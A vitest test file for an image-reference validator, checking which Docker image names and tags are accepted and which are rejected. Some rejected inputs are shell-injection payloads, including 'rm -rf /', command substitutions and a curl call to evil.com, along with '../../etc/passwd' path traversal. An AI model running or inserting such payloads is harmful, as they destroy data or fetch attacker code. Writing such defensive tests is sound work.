import { describe, it, expect } from 'vitest';
import { validateImageRef } from '../utils/image-ref';

describe('validateImageRef', () => {
    it('accepts canonical image references', () => {
        const valid = [
            'alpine',
            'alpine:3.19',
            'nginx:latest',
            'library/postgres:16',
            'ghcr.io/owner/project:v1.2.3',
            'registry.example.com:5000/team/image:tag',
            'docker.io/library/redis@sha256:abcdef1234567890',
            'node:20-alpine',
            'my-image_v2.final',
        ];
        for (const ref of valid) {
            expect(validateImageRef(ref), `expected ${ref} to be valid`).toBe(true);
        }
    });

    it.each([
        'web:1-', 'web:1..2', 'web:1.', 'web:1_', 'web:_x', 'web:_', 'web:a.-_b',
        `web:${'a'.repeat(128)}`,
        'registry.example.com:5000/team/web:1-',
        'web:1..2@sha256:abcdef1234567890',
        `${'a'.repeat(255)}:1`,
    ])('accepts a tag Docker accepts: %s', (ref) => {
        expect(validateImageRef(ref)).toBe(true);
    });

    it.each([
        'web:', 'web:-1', 'web:--version', 'web:.1', 'web:..', 'web:1+2', 'web:1 2', 'web:$(id)', 'web:1;id',
        `web:${'a'.repeat(129)}`,
        'registry.example.com:5000/team/web:-1',
        'web:@sha256:abcdef1234567890',
        '-web:1', '--version', '--config=x:1', '-:1', ':1', '_web:1', '.web:1',
        'web-:1', 'we..b:1', '../web:1', 'team/../web:1', 'web:1/../x', 'web:1@..',
        `${'a'.repeat(256)}:1`,
    ])('rejects a tag or a name that is not one: %s', (ref) => {
        expect(validateImageRef(ref)).toBe(false);
    });

    it('rejects shell-injection payloads', () => {
        const invalid = [
            '; rm -rf /',
            '$(whoami)',
            '`id`',
            'alpine && curl evil.com',
            'image | tee file',
            'image; ls',
            'image$VAR',
            'image`cmd`',
            'image\nother',
            'image"name"',
            "image'name'",
        ];
        for (const ref of invalid) {
            expect(validateImageRef(ref), `expected ${ref} to be invalid`).toBe(false);
        }
    });

    it('rejects empty and whitespace-only strings', () => {
        expect(validateImageRef('')).toBe(false);
        expect(validateImageRef('   ')).toBe(false);
        expect(validateImageRef('\t\n')).toBe(false);
    });

    it('rejects non-string inputs', () => {
        expect(validateImageRef(null)).toBe(false);
        expect(validateImageRef(undefined)).toBe(false);
        expect(validateImageRef(42)).toBe(false);
        expect(validateImageRef({})).toBe(false);
        expect(validateImageRef([])).toBe(false);
    });

    it('rejects path traversal attempts', () => {
        expect(validateImageRef('../../etc/passwd')).toBe(false);
        expect(validateImageRef('image..name')).toBe(false);
    });

    it('rejects references exceeding 255 characters', () => {
        const longRef = 'a'.repeat(256);
        expect(validateImageRef(longRef)).toBe(false);
        const atLimit = 'a'.repeat(255);
        expect(validateImageRef(atLimit)).toBe(true);
    });
});
